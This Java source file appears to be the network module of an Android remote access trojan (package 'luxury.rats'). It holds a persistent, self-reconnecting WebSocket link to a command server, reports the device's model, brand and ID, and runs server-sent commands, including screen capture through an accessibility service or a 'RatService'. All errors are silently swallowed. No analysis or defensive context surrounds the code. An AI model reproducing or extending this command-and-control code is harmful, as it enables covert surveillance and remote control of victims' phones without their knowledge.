package luxury.rats;

import android.content.Context;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

public class Net {
    private static WebSocket ws;
    private static boolean running;
    private static String deviceId;
    private static final Handler h = new Handler(Looper.getMainLooper());
    private static final OkHttpClient client =
            new OkHttpClient.Builder().pingInterval(20, TimeUnit.SECONDS).build();

    public static void start(Context c) {
        if (running) return;
        running = true;
        deviceId = Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID);
        connect(c.getApplicationContext());
    }

    private static void connect(final Context c) {
        if (!running) return;
        String base = c.getString(R.string.server_url);
        String url = base.replaceAll("/$", "") + "/?role=device&id=" + deviceId
                + "&key=" + c.getString(R.string.key);
        Request r = new Request.Builder().url(url).build();
        ws = client.newWebSocket(r, new WebSocketListener() {
            @Override public void onOpen(WebSocket w, Response resp) { sendInfo(c); }
            @Override public void onMessage(WebSocket w, String t) { handle(c, t); }
            @Override public void onFailure(WebSocket w, Throwable t, Response r) { retry(c); }
            @Override public void onClosed(WebSocket w, int code, String reason) { retry(c); }
        });
    }

    private static void retry(final Context c) {
        if (!running) return;
        h.postDelayed(() -> connect(c), 5000);
    }

    public static void send(org.json.JSONObject o) {
        try { if (ws != null) ws.send(o.toString()); } catch (Exception e) {}
    }

    private static void sendInfo(Context c) {
        try {
            org.json.JSONObject o = new org.json.JSONObject();
            o.put("type", "info");
            o.put("model", Build.MODEL);
            o.put("brand", Build.BRAND);
            o.put("sdk", Build.VERSION.SDK_INT);
            o.put("id", deviceId);
            send(o);
        } catch (Exception e) {}
    }

    private static void handle(Context c, String text) {
        try {
            org.json.JSONObject j = new org.json.JSONObject(text);
            String cmd = j.optString("cmd");
            if (cmd.equals("info")) Cmd.run(c, j);
            if (cmd.equals("screen")) {
                if (Build.VERSION.SDK_INT >= 30 && LuxAcc.self != null) LuxAcc.self.snap();
                else if (RatService.self != null) RatService.self.snap();
            } else if (!cmd.equals("info")) Cmd.run(c, j);
        } catch (Exception e) {}
    }
}
